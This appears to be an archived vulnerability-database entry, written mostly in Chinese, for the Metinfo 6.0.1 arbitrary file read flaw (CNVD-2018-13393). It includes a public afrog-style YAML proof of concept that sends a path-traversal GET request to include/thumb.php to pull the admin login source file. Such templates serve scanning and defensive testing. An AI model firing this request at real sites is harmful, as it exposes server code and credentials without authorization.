---
title: 'CNVD-2018-13393: Metinfo file read'
cve: ''
severity: 高危
type: ''
vendor: metinfo
product: Metinfo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2018/CNVD-2018-13393.yaml
biupoc_url: https://poc.biu.life/ti/jpb8LaMxyGeH_X0rw81JxDosk4RkdhMer0EAsgN78cS3TyGDqwpYHLRd1znT1M9F8ur3VMu6NupD-A
references:
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2018-13393.yaml
- https://github.com/chaitin/xray/issues/1055
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/Metinfo/
- https://s4e.io/tools/metinfo-local-file-inclusion-cnvd-2018-13393
- https://avd.aliyun.com/detail?id=AVD-2021-907672
- https://paper.seebug.org/676/
- https://www.ddosi.org/afrog/
- https://nvd.nist.gov/vuln/detail/CVE-2018-13393
---

# CNVD-2018-13393: Metinfo file read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jpb8LaMxyGeH_X0rw81JxDosk4RkdhMer0EAsgN78cS3TyGDqwpYHLRd1znT1M9F8ur3VMu6NupD-A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Metinfo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

介绍: Metinfo 6.0.1 存在任意文件读取漏洞，攻击者可通过构造恶意请求获取服务器上的任意文件。

## PoC

```yaml
id: CNVD-2018-13393

info:
  name: Metinfo file read
  author: JingLing
  severity: high
  verified: false
  description: |
    介绍: Metinfo 6.0.1 存在任意文件读取漏洞，攻击者可通过构造恶意请求获取服务器上的任意文件。
  tags: cnvd,cnvd2018,fileread,metinfo
  created: 2020/09/11

rules:
  r0:
    request:
      method: GET
      path: /include/thumb.php?dir=http\..\admin\login\login_check.php
      follow_redirects: true
    expression: response.body.bcontains(b"<?php") && response.body.bcontains(b"login_met_cookie($metinfo_admin_name);")
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2018-13393-metinfo-file-read.yaml`](../../pocs/2025/2025_cnvd-2018-13393-metinfo-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2018/CNVD-2018-13393.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2018-13393.yaml
- https://github.com/chaitin/xray/issues/1055
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/Metinfo/
- https://s4e.io/tools/metinfo-local-file-inclusion-cnvd-2018-13393
- https://avd.aliyun.com/detail?id=AVD-2021-907672
- https://paper.seebug.org/676/
- https://www.ddosi.org/afrog/
- https://nvd.nist.gov/vuln/detail/CVE-2018-13393
